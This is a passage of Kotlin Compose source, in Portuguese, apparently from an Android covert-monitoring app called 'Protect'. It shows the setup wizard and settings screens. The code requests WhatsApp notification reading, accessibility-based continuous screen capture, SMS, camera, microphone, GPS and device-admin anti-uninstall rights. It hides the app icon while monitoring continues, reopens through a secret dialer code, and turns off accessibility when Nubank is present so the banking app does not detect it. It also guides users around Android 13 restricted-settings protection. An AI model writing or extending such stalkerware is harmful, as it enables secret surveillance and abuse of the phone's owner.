                                }.isSuccess
                                if (!ok) runCatching {
                                    startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
                                }
                            },
                            modifier = Modifier.fillMaxWidth().padding(bottom = 10.dp),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF39FF14))
                        ) {
                            Text("⚡  Desativar Otimização de Bateria", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 12.sp)
                        }
                        val batteryHint = run {
                            val mfr = Build.MANUFACTURER.lowercase()
                            val br  = Build.BRAND.lowercase()
                            when {
                                "xiaomi" in mfr || "redmi" in br || "poco" in br ->
                                    "Na tela que abrir, toque em \"Economia de bateria\" → selecione \"Sem restrições\"."
                                "huawei" in mfr || "honor" in br ->
                                    "Ative \"App protegido\" ou selecione \"Sem restrições\"."
                                "samsung" in mfr ->
                                    "Confirme \"Permitir\" → vá em Apps → Protect → Bateria → \"Sem restrições\"."
                                "lge" in mfr || "lg" in br ->
                                    "Selecione Protect na lista e escolha \"Sem restrições\" ou \"Não otimizado\"."
                                "oppo" in mfr || "realme" in br ->
                                    "Selecione Protect → toque em \"Sem restrições\"."
                                "vivo" in mfr ->
                                    "Selecione Protect → \"Não restringir\"."
                                "sony" in mfr ->
                                    "Desative o modo STAMINA para Protect ou selecione \"Não otimizado\"."
                                "asus" in mfr ->
                                    "Mude o filtro para 'Todos os apps' → selecione Protect → \"Não otimizar\"."
                                else ->
                                    "Confirme \"Permitir\" no diálogo que aparecer."
                            }
                        }
                        Text(
                            batteryHint,
                            color = Color(0xFF8E94A5), fontSize = 10.sp, lineHeight = 14.sp,
                            modifier = Modifier.padding(bottom = 10.dp)
                        )
                    }

                    if (!hasAccessibility) {
                        if (hasNubank) {
                            Box(
                                Modifier
                                    .fillMaxWidth()
                                    .background(Color(0xFF1A0A2E), RoundedCornerShape(10.dp))
                                    .padding(12.dp)
                                    .padding(bottom = 10.dp)
                            ) {
                                Column {
                                    Text(
                                        "⚠️  Nubank detectado — Acessibilidade desativada",
                                        color = Color(0xFFE040FB), fontSize = 12.sp, fontWeight = FontWeight.Bold
                                    )
                                    Spacer(Modifier.height(4.dp))
                                    Text(
                                        "O Nubank detecta serviços de acessibilidade e força a desinstalação do app monitorado. A ativação de acessibilidade foi bloqueada automaticamente para proteger o app.",
                                        color = Color(0xFF8E94A5), fontSize = 11.sp, lineHeight = 15.sp
                                    )
                                }
                            }
                        } else {
                            Button(
                                onClick = { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) },
                                modifier = Modifier.fillMaxWidth().padding(bottom = 10.dp),
                                shape = RoundedCornerShape(12.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF7C3AED))
                            ) {
                                Text("♿  Ativar Captura de Tela Permanente", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 12.sp)
                            }
                            Text(
                                "Configurações → Acessibilidade → Protect → Ativar.",
                                color = Color(0xFF8E94A5), fontSize = 10.sp, lineHeight = 14.sp,
                                modifier = Modifier.padding(bottom = 10.dp)
                            )
                        }
                    }

                    if (!hasWhatsAppListener) {
                        Button(
                            onClick = { startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) },
                            modifier = Modifier.fillMaxWidth().padding(bottom = 10.dp),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF25D366))
                        ) {
                            Text("💬  Permitir Ler Notificações do WhatsApp", color = Color.Black, fontWeight = FontWeight.Bold, fontSize = 12.sp)
                        }
                        Text(
                            "Configurações → Acesso às notificações → Protect → Ativar.",
                            color = Color(0xFF8E94A5), fontSize = 10.sp, lineHeight = 14.sp,
                            modifier = Modifier.padding(bottom = 10.dp)
                        )
                    }

                    if (!hasAllFiles && Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                        Button(
                            onClick = { startActivity(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION)) },
                            modifier = Modifier.fillMaxWidth().padding(bottom = 10.dp),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                        ) {
                            Text("📂  Permitir Acesso a Todos os Arquivos", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 12.sp)
                        }
                    }

                    if (!hasAdmin) {
                        Button(
                            onClick = {
                                adminLauncher.launch(
                                    Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                                        putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent)
                                        putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                                            "Ativa proteção contra desinstalação e permite bloqueio/limpeza remota.")
                                    }
                                )
                            },
                            modifier = Modifier.fillMaxWidth().padding(bottom = 10.dp),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF9900))
                        ) {
                            Text("⚙️  Ativar Administrador do Dispositivo", color = Color.Black, fontWeight = FontWeight.Bold, fontSize = 12.sp)
                        }
                    }

                    // ── Atalhos rápidos (sempre visíveis para facilitar re-ativação pós-reinstall) ──
                    androidx.compose.material3.HorizontalDivider(
                        modifier = Modifier.padding(vertical = 10.dp),
                        color = Color(0xFF1E2235)
                    )
                    Text(
                        "⚡  Atalhos Rápidos",
                        color = Color(0xFF8E94A5), fontSize = 11.sp, fontWeight = FontWeight.Bold,
                        modifier = Modifier.padding(bottom = 8.dp)
                    )
                    Row(Modifier.fillMaxWidth(), Arrangement.spacedBy(8.dp)) {
                        // Botão 1: Acesso às Notificações
                        Button(
                            onClick = { startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) },
                            modifier = Modifier.weight(1f),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF1B3A5C))
                        ) {
                            Column(horizontalAlignment = androidx.compose.ui.Alignment.CenterHorizontally) {
                                Text("🔔", fontSize = 18.sp)
                                Text("Notificações", color = Color(0xFF00D2FF), fontSize = 10.sp, fontWeight = FontWeight.Bold)
                                Text("Acesso", color = Color(0xFF8E94A5), fontSize = 9.sp)
                            }
                        }
                        // Botão 2: Acessibilidade (oculto se Nubank instalado)
                        if (!hasNubank) {
                            Button(
                                onClick = { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) },
                                modifier = Modifier.weight(1f),
                                shape = RoundedCornerShape(12.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF2D1B69))
                            ) {
                                Column(horizontalAlignment = androidx.compose.ui.Alignment.CenterHorizontally) {
                                    Text("♿", fontSize = 18.sp)
                                    Text("Acessibilidade", color = Color(0xFFB794F4), fontSize = 10.sp, fontWeight = FontWeight.Bold)
                                    Text("Serviço", color = Color(0xFF8E94A5), fontSize = 9.sp)
                                }
                            }
                        }
                    }
                    Text(
                        "Use estes atalhos após reinstalar o app para reativar o monitoramento.",
                        color = Color(0xFF8E94A5), fontSize = 9.5.sp, lineHeight = 13.sp,
                        modifier = Modifier.padding(top = 6.dp, bottom = 8.dp)
                    )
                    androidx.compose.material3.HorizontalDivider(
                        modifier = Modifier.padding(bottom = 10.dp),
                        color = Color(0xFF1E2235)
                    )
                    // ── fim atalhos rápidos ────────────────────────────────────────────────────────

                    Row(Modifier.fillMaxWidth(), Arrangement.spacedBy(10.dp)) {
                        OutlinedButton(
                            onClick = { startPermissionFlow() },
                            modifier = Modifier.weight(1f), shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.outlinedButtonColors(contentColor = Color(0xFF00D2FF))
                        ) { Text("Solicitar Novamente", fontSize = 12.sp) }

                        Button(
                            onClick = { openAppSettings() },
                            modifier = Modifier.weight(1f), shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF2A85))
                        ) { Text("Abrir Configurações", fontSize = 12.sp) }
                    }
                } else {
                    Box(
                        Modifier
                            .fillMaxWidth()
                            .background(Color(0xFF1A2E1A), RoundedCornerShape(12.dp))
                            .padding(14.dp),
                        Alignment.Center
                    ) {
                        Text("✅  Todas as permissões concedidas. App pronto!", color = Color(0xFF39FF14), fontWeight = FontWeight.SemiBold, fontSize = 13.sp)
                    }
                    // Atalhos rápidos — visíveis mesmo quando tudo está OK
                    Spacer(Modifier.height(12.dp))
                    Text(
                        "⚡  Atalhos Rápidos (pós-reinstall)",
                        color = Color(0xFF8E94A5), fontSize = 11.sp, fontWeight = FontWeight.Bold,
                        modifier = Modifier.padding(bottom = 8.dp)
                    )
                    Row(Modifier.fillMaxWidth(), Arrangement.spacedBy(8.dp)) {
                        Button(
                            onClick = { startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) },
                            modifier = Modifier.weight(1f),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF1B3A5C))
                        ) {
                            Column(horizontalAlignment = androidx.compose.ui.Alignment.CenterHorizontally) {
                                Text("🔔", fontSize = 18.sp)
                                Text("Notificações", color = Color(0xFF00D2FF), fontSize = 10.sp, fontWeight = FontWeight.Bold)
                                Text("Acesso", color = Color(0xFF8E94A5), fontSize = 9.sp)
                            }
                        }
                        if (!hasNubank) {
                            Button(
                                onClick = { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) },
                                modifier = Modifier.weight(1f),
                                shape = RoundedCornerShape(12.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF2D1B69))
                            ) {
                                Column(horizontalAlignment = androidx.compose.ui.Alignment.CenterHorizontally) {
                                    Text("♿", fontSize = 18.sp)
                                    Text("Acessibilidade", color = Color(0xFFB794F4), fontSize = 10.sp, fontWeight = FontWeight.Bold)
                                    Text("Serviço", color = Color(0xFF8E94A5), fontSize = 9.sp)
                                }
                            }
                        }
                    }
                }
            }

            // ── Ocultar app ────────────────────────────────────────────────
            SectionCard {
                Label("OCULTAR APLICATIVO")
                Spacer(Modifier.height(10.dp))
                Text(
                    "Remove o ícone do app. O monitoramento continua ativo em segundo plano.",
                    color = Color(0xFF8E94A5), fontSize = 12.sp, lineHeight = 18.sp,
                    modifier = Modifier.padding(bottom = 14.dp)
                )
                // Botão sempre disponível — funciona em todos os Android e OEMs,
                // independentemente de permissões pendentes
                Button(
                    onClick = { showHideDialog = true },
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(12.dp),
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF1E1030))
                ) {
                    Text("🙈  Ocultar App Agora", color = Color(0xFFFF2A85), fontWeight = FontWeight.Bold, fontSize = 14.sp)
                }
                Spacer(Modifier.height(8.dp))
                // Botão para ir direto às configurações nativas do launcher (Samsung One UI e outros)
                val launcherBrandLabel = run {
                    val mfr = Build.MANUFACTURER.lowercase()
                    val br  = Build.BRAND.lowercase()
                    when {
                        "samsung" in mfr              -> "Samsung One UI"
                        "xiaomi" in mfr || "redmi" in br || "poco" in br -> "Xiaomi MIUI"
                        "huawei" in mfr || "honor" in br -> "Huawei/Honor"
                        "oppo" in mfr || "realme" in br  -> "Oppo/Realme"
                        "vivo" in mfr                 -> "Vivo"
                        else                          -> "Launcher"
                    }
                }
                Button(
                    onClick = { showLauncherHideHintDialog = true },
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(12.dp),
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF0D1826))
                ) {
                    Text("📱  Ocultar na Gaveta ($launcherBrandLabel)", color = Color(0xFF00D2FF), fontWeight = FontWeight.Bold, fontSize = 13.sp)
                }
                Spacer(Modifier.height(6.dp))
                Text(
                    "Detecta o seu aparelho e abre a tela certa para ocultar o app da gaveta.",
                    color = Color(0xFF8E94A5), fontSize = 10.sp, lineHeight = 14.sp,
                    modifier = Modifier.padding(bottom = 8.dp)
                )
                Spacer(Modifier.height(2.dp))
                // Aviso contextual inteligente — apenas informativo, não bloqueia o botão
                val missingPermsHide = listOf(
                    hasLocation, hasBgLocation, hasCamera, hasMic, hasPhone, hasSms,
                    hasActivity, hasNotify, hasAccessibility, hasAdmin, hasWhatsAppListener, hasAllFiles
                ).count { !it }
                when {
                    missingPermsHide > 0 ->
                        Text(
                            "⚠️ $missingPermsHide permissão(ões) pendente(s) — o monitoramento pode ser limitado.",
                            color = Color(0xFFFF9900), fontSize = 11.sp, lineHeight = 15.sp,
                            modifier = Modifier.padding(bottom = 4.dp)
                        )
                    isBatteryOptimized ->
                        Text(
                            "⚠️ Desative a otimização de bateria para manter o serviço ativo.",
                            color = Color(0xFFFF9900), fontSize = 11.sp, lineHeight = 15.sp,
                            modifier = Modifier.padding(bottom = 4.dp)
                        )
                    else -> Spacer(Modifier.height(0.dp)) // tudo ok — sem aviso
                }
                Text("Para reabrir: disque *#*#7777#*#*", color = Color(0xFF8E94A5), fontSize = 11.sp)
            }

            // ── Guia de compatibilidade por marca ──────────────────────────
            BrandCompatibilityCard()

            // ── Desvincular ────────────────────────────────────────────────
            SectionCard {
                Label("CONTA")
                Spacer(Modifier.height(10.dp))
                OutlinedButton(
                    onClick = { showUnlinkDialog = true },
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(12.dp),
                    colors = ButtonDefaults.outlinedButtonColors(contentColor = Color(0xFFFF3838)),
                    border = androidx.compose.foundation.BorderStroke(1.dp, Color(0xFFFF3838).copy(alpha = 0.4f))
                ) {
                    Text("Desvincular Aparelho", fontWeight = FontWeight.Bold)
                }
            }

            Spacer(Modifier.height(24.dp))
        }
    }

    // ═══════════════════════════════════════════════════════════════════════
    // WIZARD SCREEN — configuração automática passo a passo
    // Steps reais: 0=welcome 1=runtime 2=restricted(Android13+) 3=notify 4=a11y 5=battery 6=admin 7=done
    // Se needsRestrictedSettings=false, passo 1 pula direto para 3.
    // ═══════════════════════════════════════════════════════════════════════
    @Composable
    fun WizardScreen(onDone: () -> Unit) {
        val context = this

        var step by remember { mutableStateOf(0) }
        var runtimeLaunched by remember { mutableStateOf(false) }
        var showNextAfterRuntime by remember { mutableStateOf(false) }

        val hasNotify        by hasWhatsAppListenerState
        val hasAccessibility by hasAccessibilityState
        val hasAdmin         by hasAdminState
        val hasLocation      by hasLocationState
        val hasCamera        by hasCameraState
        val hasMic           by hasMicState

        // Detecta se o APK foi instalado por fonte que exige "Configurações Restritas"
        // (Android 13+). Instalações via ADB (installer=null) são fontes confiáveis
        // para o sistema — o menu de 3 pontinhos não aparece no Info do App nesses
        // casos. Somente installs via gerenciador de arquivos / navegador precisam
        // dessa etapa. Se o NotificationListener já estiver ativo, o passo é pulado.
        val needsRestrictedSettings = remember {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.TIRAMISU) {
                false // Android 12 ou inferior: sem configurações restritas
            } else if (WhatsAppNotificationListener.isEnabled(this)) {
                false // Listener já ativo — passo desnecessário
            } else {
                val installer = runCatching {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R)
                        packageManager.getInstallSourceInfo(packageName).installingPackageName
                    else
                        @Suppress("DEPRECATION") packageManager.getInstallerPackageName(packageName)
                }.getOrNull()
                // null  = ADB install (fonte confiável, 3 pontinhos não aparecem)
                // "com.android.vending" = Play Store (sem restrição)
                // qualquer outro valor = sideload via gerenciador/navegador (precisa de desbloqueio)
                installer != null && installer != "com.android.vending"
            }
        }

        // Passo 1: dispara o flow de runtime permissions automaticamente
        LaunchedEffect(step) {
            if (step == 1 && !runtimeLaunched) {
                runtimeLaunched = true
                startPermissionFlow()
                delay(3000)
                showNextAfterRuntime = true
            }
        }

        // Passo 2: se usuário voltou do Info do App e o listener já está ativo,
        // avança automaticamente (raro, mas acontece em alguns OEMs que auto-concedem)
        LaunchedEffect(hasNotify) {
            if (step == 2 && hasNotify) { delay(400); step = 3 }
        }

        // Passo 3: auto-avança quando NotificationListener for ativado
        LaunchedEffect(hasNotify) {
            if (step == 3 && hasNotify) { delay(600); step = 4 }
        }

        // Passo 4: auto-avança quando Acessibilidade for ativada
        LaunchedEffect(hasAccessibility) {
            if (step == 4 && hasAccessibility) { delay(600); step = 5 }
        }

        // ── Cálculos para barra de progresso (exclui passo 2 se não necessário) ──
        val displayTotal = if (needsRestrictedSettings) 7 else 6
        val displayStep  = if (!needsRestrictedSettings && step >= 3) step - 1 else step

        Column(
            modifier = Modifier
                .fillMaxSize()
                .background(Color(0xFF0A0B10))
                .verticalScroll(rememberScrollState())
                .padding(horizontal = 24.dp),
            horizontalAlignment = Alignment.CenterHorizontally
        ) {
            Spacer(Modifier.height(48.dp))

            // ── Logo ──────────────────────────────────────────────────────
            Box(
                Modifier
                    .size(80.dp)
                    .background(Color(0xFF0D1826), RoundedCornerShape(24.dp))
                    .border(1.5.dp, Color(0xFF00D2FF).copy(alpha = 0.4f), RoundedCornerShape(24.dp)),
                Alignment.Center
            ) { Text("🛡️", fontSize = 38.sp) }

            Spacer(Modifier.height(14.dp))
            Text("Configuração Automática", fontSize = 22.sp, fontWeight = FontWeight.Bold, color = Color(0xFF00D2FF))

            // ── Barra de progresso ────────────────────────────────────────
            Spacer(Modifier.height(20.dp))
            val progress = if (displayStep >= displayTotal) 1f else displayStep / displayTotal.toFloat()
            Box(
                Modifier
                    .fillMaxWidth()
                    .height(6.dp)
                    .background(Color(0xFF1E2235), RoundedCornerShape(3.dp))
            ) {
                Box(
                    Modifier
                        .fillMaxWidth(progress)
                        .height(6.dp)
                        .background(Color(0xFF00D2FF), RoundedCornerShape(3.dp))
                )
            }
            Spacer(Modifier.height(8.dp))
            Text(
                if (displayStep < displayTotal) "Passo ${displayStep + 1} de $displayTotal" else "Concluído!",
                color = Color(0xFF8E94A5), fontSize = 11.sp
            )
            Spacer(Modifier.height(24.dp))

            // ── Conteúdo do passo ─────────────────────────────────────────
            Card(
                modifier = Modifier
                    .fillMaxWidth()
                    .border(1.dp, Color(0xFF252630), RoundedCornerShape(20.dp)),
                colors = CardDefaults.cardColors(containerColor = Color(0xFF12141D)),
                shape = RoundedCornerShape(20.dp)
            ) {
                Column(Modifier.padding(24.dp), horizontalAlignment = Alignment.CenterHorizontally) {

                    when (step) {

                        // ── 0: Boas-vindas ────────────────────────────────────────
                        0 -> {
                            Text("👋", fontSize = 42.sp)
                            Spacer(Modifier.height(12.dp))
                            Text("Tudo automático!", fontSize = 18.sp, fontWeight = FontWeight.Bold, color = Color.White, textAlign = TextAlign.Center)
                            Spacer(Modifier.height(10.dp))
                            Text(
                                "O app vai solicitar todas as permissões necessárias.\n\nVocê precisará tocar em apenas 4 a 6 botões. Siga as instruções de cada passo.",
                                color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 20.sp, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(8.dp))
                            val previewItems = buildList {
                                add("📋" to "Permissões básicas (câmera, GPS, microfone…)")
                                if (needsRestrictedSettings)
                                    add("🔓" to "Permitir configurações restritas (Android 13+)")
                                add("💬" to "Monitoramento do WhatsApp")
                                add("♿" to "Captura de tela contínua")
                                add("🔋" to "Proteção contra suspensão de bateria")
                                add("⚙️" to "Administrador do dispositivo")
                            }
                            previewItems.forEach { (emoji, label) ->
                                Row(
                                    Modifier.fillMaxWidth().padding(vertical = 4.dp),
                                    verticalAlignment = Alignment.CenterVertically
                                ) {
                                    Text(emoji, fontSize = 16.sp, modifier = Modifier.width(28.dp))
                                    Text(label, color = Color(0xFF8E94A5), fontSize = 12.sp, lineHeight = 16.sp)
                                }
                            }
                            Spacer(Modifier.height(20.dp))
                            Button(
                                onClick = { step = 1 },
                                modifier = Modifier.fillMaxWidth().height(52.dp),
                                shape = RoundedCornerShape(14.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                            ) {
                                Text("▶  Iniciar configuração", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 16.sp)
                            }
                            Spacer(Modifier.height(10.dp))
                            TextButton(onClick = { onDone() }) {
                                Text("Pular configuração", color = Color(0xFF8E94A5), fontSize = 12.sp)
                            }
                        }

                        // ── 1: Permissões de runtime ──────────────────────────────
                        1 -> {
                            Text("📋", fontSize = 42.sp)
                            Spacer(Modifier.height(12.dp))
                            Text("Permissões Básicas", fontSize = 18.sp, fontWeight = FontWeight.Bold, color = Color.White, textAlign = TextAlign.Center)
                            Spacer(Modifier.height(10.dp))
                            Text(
                                "Os diálogos de permissão abrirão automaticamente.\n\nToque em \"Permitir\" em cada um para liberar câmera, GPS, microfone, SMS e mais.",
                                color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 20.sp, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(18.dp))
                            if (!showNextAfterRuntime && !(hasLocation && hasCamera && hasMic)) {
                                CircularProgressIndicator(modifier = Modifier.size(36.dp), color = Color(0xFF00D2FF), strokeWidth = 3.dp)
                                Spacer(Modifier.height(10.dp))
                                Text("Aguardando permissões…", color = Color(0xFF8E94A5), fontSize = 12.sp)
                            }
                            if (showNextAfterRuntime || (hasLocation && hasCamera && hasMic)) {
                                Spacer(Modifier.height(10.dp))
                                Button(
                                    // Se Android 13+ e sideloaded → passo de configurações restritas; senão → notify
                                    onClick = { step = if (needsRestrictedSettings) 2 else 3 },
                                    modifier = Modifier.fillMaxWidth().height(52.dp),
                                    shape = RoundedCornerShape(14.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                                ) {
                                    Text("Próximo →", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 16.sp)
                                }
                            }
                        }

                        // ── 2: Permitir configurações restritas (Android 13+) ─────
                        2 -> {
                            Text("🔓", fontSize = 42.sp)
                            Spacer(Modifier.height(12.dp))
                            Text(
                                "Permitir Configurações Restritas",
                                fontSize = 18.sp, fontWeight = FontWeight.Bold, color = Color.White, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(10.dp))
                            Text(
                                "No Android 13 ou superior, apps instalados fora da Play Store precisam de uma permissão extra antes de poder ativar Acessibilidade e acesso às Notificações.",
                                color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 20.sp, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(16.dp))

                            // Destaque visual do passo a passo
                            val rSteps = listOf(
                                "⚙️" to "Toque em \"Abrir Info do App\" abaixo",
                                "⋮"  to "Toque nos três pontinhos (⋮) no canto superior direito",
                                "🔓" to "Selecione \"Permitir configurações restritas\"",
                                "✔️" to "Confirme no diálogo e volte para o app"
                            )
                            rSteps.forEach { (icon, desc) ->
                                Row(
                                    Modifier
                                        .fillMaxWidth()
                                        .padding(vertical = 5.dp)
                                        .background(Color(0xFF1A1D2E), RoundedCornerShape(10.dp))
                                        .padding(horizontal = 12.dp, vertical = 8.dp),
                                    verticalAlignment = Alignment.CenterVertically
                                ) {
                                    Text(icon, fontSize = 18.sp, modifier = Modifier.width(30.dp), textAlign = TextAlign.Center)
                                    Spacer(Modifier.width(10.dp))
                                    Text(desc, color = Color(0xFFCDD5E0), fontSize = 12.sp, lineHeight = 17.sp, modifier = Modifier.weight(1f))
                                }
                            }

                            Spacer(Modifier.height(6.dp))
                            // Aviso: não é possível detectar automaticamente; usuário confirma após voltar
                            Box(
                                Modifier
                                    .fillMaxWidth()
                                    .background(Color(0xFF2A2010), RoundedCornerShape(10.dp))
                                    .padding(10.dp)
                            ) {
                                Text(
                                    "⚠️  Esta permissão não é detectável automaticamente. Após concluí-la, toque em \"Já fiz isso\" abaixo.",
                                    color = Color(0xFFFFD700), fontSize = 11.sp, lineHeight = 15.sp
                                )
                            }
                            Spacer(Modifier.height(16.dp))

                            Button(
                                onClick = {
                                    startActivity(
                                        Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
                                            data = Uri.fromParts("package", packageName, null)
                                        }
                                    )
                                },
                                modifier = Modifier.fillMaxWidth().height(52.dp),
                                shape = RoundedCornerShape(14.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF9900))
                            ) {
                                Text("⚙️  Abrir Info do App", color = Color.Black, fontWeight = FontWeight.Bold, fontSize = 15.sp)
                            }
                            Spacer(Modifier.height(10.dp))
                            Button(
                                onClick = { step = 3 },
                                modifier = Modifier.fillMaxWidth().height(48.dp),
                                shape = RoundedCornerShape(14.dp),
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF1E2235))
                            ) {
                                Text("Já fiz isso → Próximo", color = Color(0xFF00D2FF), fontWeight = FontWeight.Bold, fontSize = 14.sp)
                            }
                        }

                        // ── 3: Notification Listener (WhatsApp) ───────────────────
                        3 -> {
                            Text("💬", fontSize = 42.sp)
                            Spacer(Modifier.height(12.dp))
                            Text("Monitorar WhatsApp", fontSize = 18.sp, fontWeight = FontWeight.Bold, color = Color.White, textAlign = TextAlign.Center)
                            Spacer(Modifier.height(10.dp))
                            Text(
                                "Para ler mensagens do WhatsApp, o app precisa de acesso às notificações.",
                                color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 20.sp, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(14.dp))
                            listOf(
                                "Toque em \"Abrir Configurações\" abaixo",
                                "Encontre \"Protect\" na lista e ative o interruptor",
                                "Confirme \"Permitir\" no diálogo que aparecer",
                                "Volte para o app — avanço automático"
                            ).forEachIndexed { i, s ->
                                Row(Modifier.fillMaxWidth().padding(vertical = 3.dp), verticalAlignment = Alignment.Top) {
                                    Box(Modifier.size(20.dp).background(Color(0xFF25D366).copy(alpha = 0.2f), CircleShape), Alignment.Center) {
                                        Text("${i+1}", color = Color(0xFF25D366), fontSize = 10.sp, fontWeight = FontWeight.Bold)
                                    }
                                    Spacer(Modifier.width(8.dp))
                                    Text(s, color = Color(0xFF8E94A5), fontSize = 12.sp, lineHeight = 17.sp, modifier = Modifier.weight(1f))
                                }
                            }
                            Spacer(Modifier.height(18.dp))
                            if (hasNotify) {
                                Box(Modifier.fillMaxWidth().background(Color(0xFF1A3024), RoundedCornerShape(10.dp)).padding(12.dp), Alignment.Center) {
                                    Row(verticalAlignment = Alignment.CenterVertically) {
                                        Icon(Icons.Default.CheckCircle, null, tint = Color(0xFF39FF14), modifier = Modifier.size(18.dp))
                                        Spacer(Modifier.width(8.dp))
                                        Text("Acesso concedido! Avançando…", color = Color(0xFF39FF14), fontWeight = FontWeight.SemiBold, fontSize = 13.sp)
                                    }
                                }
                            } else {
                                Button(
                                    onClick = { startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) },
                                    modifier = Modifier.fillMaxWidth().height(52.dp),
                                    shape = RoundedCornerShape(14.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF25D366))
                                ) { Text("Abrir Configurações", color = Color.Black, fontWeight = FontWeight.Bold, fontSize = 15.sp) }
                                Spacer(Modifier.height(10.dp))
                                TextButton(onClick = { step = 4 }) {
                                    Text("Pular esta etapa", color = Color(0xFF8E94A5), fontSize = 12.sp)
                                }
                            }
                        }

                        // ── 4: Acessibilidade ─────────────────────────────────────
                        4 -> {
                            Text("♿", fontSize = 42.sp)
                            Spacer(Modifier.height(12.dp))
                            Text("Captura de Tela Contínua", fontSize = 18.sp, fontWeight = FontWeight.Bold, color = Color.White, textAlign = TextAlign.Center)
                            Spacer(Modifier.height(10.dp))
                            Text(
                                "O serviço de Acessibilidade permite capturar a tela sem interrupção, mesmo com o app em segundo plano.",
                                color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 20.sp, textAlign = TextAlign.Center
                            )
                            Spacer(Modifier.height(14.dp))
                            listOf(
                                "Toque em \"Abrir Configurações\" abaixo",
                                "Encontre \"Protect\" em Acessibilidade e toque",
                                "Ative o interruptor e confirme \"Permitir\"",
                                "Volte para o app — avanço automático"
                            ).forEachIndexed { i, s ->
                                Row(Modifier.fillMaxWidth().padding(vertical = 3.dp), verticalAlignment = Alignment.Top) {
                                    Box(Modifier.size(20.dp).background(Color(0xFFB794F4).copy(alpha = 0.2f), CircleShape), Alignment.Center) {
                                        Text("${i+1}", color = Color(0xFFB794F4), fontSize = 10.sp, fontWeight = FontWeight.Bold)
                                    }
                                    Spacer(Modifier.width(8.dp))
                                    Text(s, color = Color(0xFF8E94A5), fontSize = 12.sp, lineHeight = 17.sp, modifier = Modifier.weight(1f))
                                }
                            }
                            Spacer(Modifier.height(18.dp))
                            if (hasAccessibility) {
                                Box(Modifier.fillMaxWidth().background(Color(0xFF1A3024), RoundedCornerShape(10.dp)).padding(12.dp), Alignment.Center) {
                                    Row(verticalAlignment = Alignment.CenterVertically) {
                                        Icon(Icons.Default.CheckCircle, null, tint = Color(0xFF39FF14), modifier = Modifier.size(18.dp))
                                        Spacer(Modifier.width(8.dp))
                                        Text("Acessibilidade ativa! Avançando…", color = Color(0xFF39FF14), fontWeight = FontWeight.SemiBold, fontSize = 13.sp)
                                    }
                                }
                            } else {
                                Button(
                                    onClick = { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) },
                                    modifier = Modifier.fillMaxWidth().height(52.dp),
                                    shape = RoundedCornerShape(14.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF7C3AED))
                                ) { Text("Abrir Configurações", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 15.sp) }
                                Spacer(Modifier.height(10.dp))
                                TextButton(onClick = { step = 5 }) {
                                    Text("Pular esta etapa", color = Color(0xFF8E94A5), fontSize = 12.sp)
                                }
                            }
                        }

                        // ── 5: Bateria ────────────────────────────────────────────
                        5 -> {
                            val isBatteryOk = !isBatteryOptimizedFor(context)
                            Text("🔋", fontSize = 42.sp)
